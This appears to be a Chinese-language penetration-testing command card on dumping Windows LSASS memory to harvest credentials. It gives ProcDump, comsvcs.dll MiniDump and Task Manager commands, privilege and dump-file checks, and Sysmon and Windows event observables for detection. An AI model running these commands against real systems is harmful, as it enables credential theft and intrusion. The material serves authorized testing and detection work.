# LSASS 转储变体（R-POST-06）

服务：LSASS 进程内存 ｜ 端口：— ｜ 动作：使用 ProcDump、comsvcs MiniDump 与任务管理器三种路径转储进程内存并校验文件头 ｜ 工具：`procdump64`、`rundll32`、`comsvcs.dll`、`taskmgr`、`Format-Hex` ｜ 适用系统与版本：Windows 10/11；ProcDump v12.x；管理员高完整性会话且启用 SeDebugPrivilege ｜ 前提：授权目标；目标进程需 SELECT/DUP 权限；转储文件含真实凭据，只在受控目录保存，解析后立刻删除 ｜ 占位符：`<PID>`、`<DUMP_PATH>` ｜ 证据状态：靶场实测

## 准备与权限

`Get-Process lsass | Select-Object Id,ProcessName`
条件：取得 lsass.exe 的 PID 作为转储参数时使用。
作用：输出 lsass 的 PID 与进程名；属主应为 `NT AUTHORITY\SYSTEM`，普通权限无法读取其内存。
`whoami /priv | Select-String "SeDebugPrivilege|SeImpersonatePrivilege"`
条件：确认当前令牌是否具备调试或模拟特权时使用。
作用：管理员高完整性会话两项通常为 Enabled；Medium 令牌没有这两项，转储会失败。

## ProcDump 路径

`procdump64.exe -accepteula -ma <PID> <DUMP_PATH>`
条件：具备 SeDebugPrivilege 且输出目录可写时使用；只对授权目标执行。
作用：`-ma` 写 Full dump（含完整内存），`-mac` 压缩 Full，`-mt` 写 Triage；成功输出 `Dump 1 complete`；对非特权进程的自测在普通令牌下返回失败。
`Format-Hex -Path <DUMP_PATH> -Count 8`
条件：确认输出文件是否为合法 minidump 时使用。
作用：合法 minidump 以 `4D 44 4D 50`（`MDMP`）开头；若文件仍被占用会提示无法访问，先结束目标进程或等待写入完成。

## comsvcs MiniDump 路径

`rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID> <DUMP_PATH> full`
条件：ProcDump 不可用或被拦截时的备选方式；需管理员高完整性。
作用：调用 comsvcs.dll 的 MiniDump 导出，参数为 PID、输出路径与 full；输出文件为大体积完整转储（实测对自有进程可生成数百 MB），创建后需立即清理。
`Get-Item <DUMP_PATH> | Select-Object Length`
条件：核对转储文件大小是否符合完整转储预期时使用。
作用：仅有几十到几百 KB 时通常不是完整内存转储，可能是权限不足或输出被截断。

## 任务管理器与检测事件

`taskmgr`
条件：需要图形界面路径转储时使用（仅授权桌面会话）。
作用：在任务管理器「详细信息」中右键 lsass.exe > 创建转储文件；部分系统版本要求管理员，且会留存转储到 `%TEMP%`。
`Get-WinEvent -FilterHashtable @{LogName="Security"; ID=4688} -MaxEvents 5`
条件：查看进程创建事件以确认哪些进程发起了转储时使用。
作用：无管理员权限读取 Security 日志会报 `Attempted to perform an unauthorized operation`；高完整性会话可看到 procdump/rundll32 的完整命令行。

## 预期输出与失败分支

- 普通令牌下 `procdump64 -ma` 对自有进程返回 `rc=1`，且不生成可解析的完整转储；对 lsass 需 SeDebugPrivilege。
- `rundll32 comsvcs.dll MiniDump` 在普通令牌下创建输出文件后无法读取，先从输出大小与实际权限判断，不要当作成功。
- 转储文件写入后立即被目标进程占用或杀软隔离，应记录失败分支并清理残留。
- 不含敏感内容的 dump 文件不提交、不入库，解析后删除。

## 判读要点

- 三条路径的差异在是否需要调试特权、是否写完整内存与检测面；完整命令细节另见 [LSASS转储](../命令卡/凭据命令卡/LSASS转储.md)。
- 离线解析工具与输出字段见 [LSASS内存转储](../LSASS内存转储-T1003.001.md)。
- 与 [本地凭据收集](本地凭据收集.md) 配合：LSASS 给内存凭据，SAM/LSA 给本地哈希与缓存凭据。

## 对应检测观测

- Sysmon 10（访问 lsass.exe，GrantedAccess 含 0x1FFFFF/0x1010）、Sysmon 11（.dmp 文件创建）。
- Windows 4688 创建 procdump.exe / rundll32.exe 带 comsvcs MiniDump 参数；4672 记录调试特权启用。
- 检测规则入口：[Sysmon日志采集](../../../检测响应/Sysmon日志采集/README.md)、[Windows审计证据](../../../检测响应/Windows审计证据/README.md)。

## 相关

- 上级索引：[后渗透命令卡 README](README.md)；同批：[本地凭据收集](本地凭据收集.md)、[DPAPI与浏览器](DPAPI与浏览器.md)。

## 来源与许可

库内出处：项目补写（MIT）；命令依据隔离靶场中对应系统工具实测与官方文档核对整理。
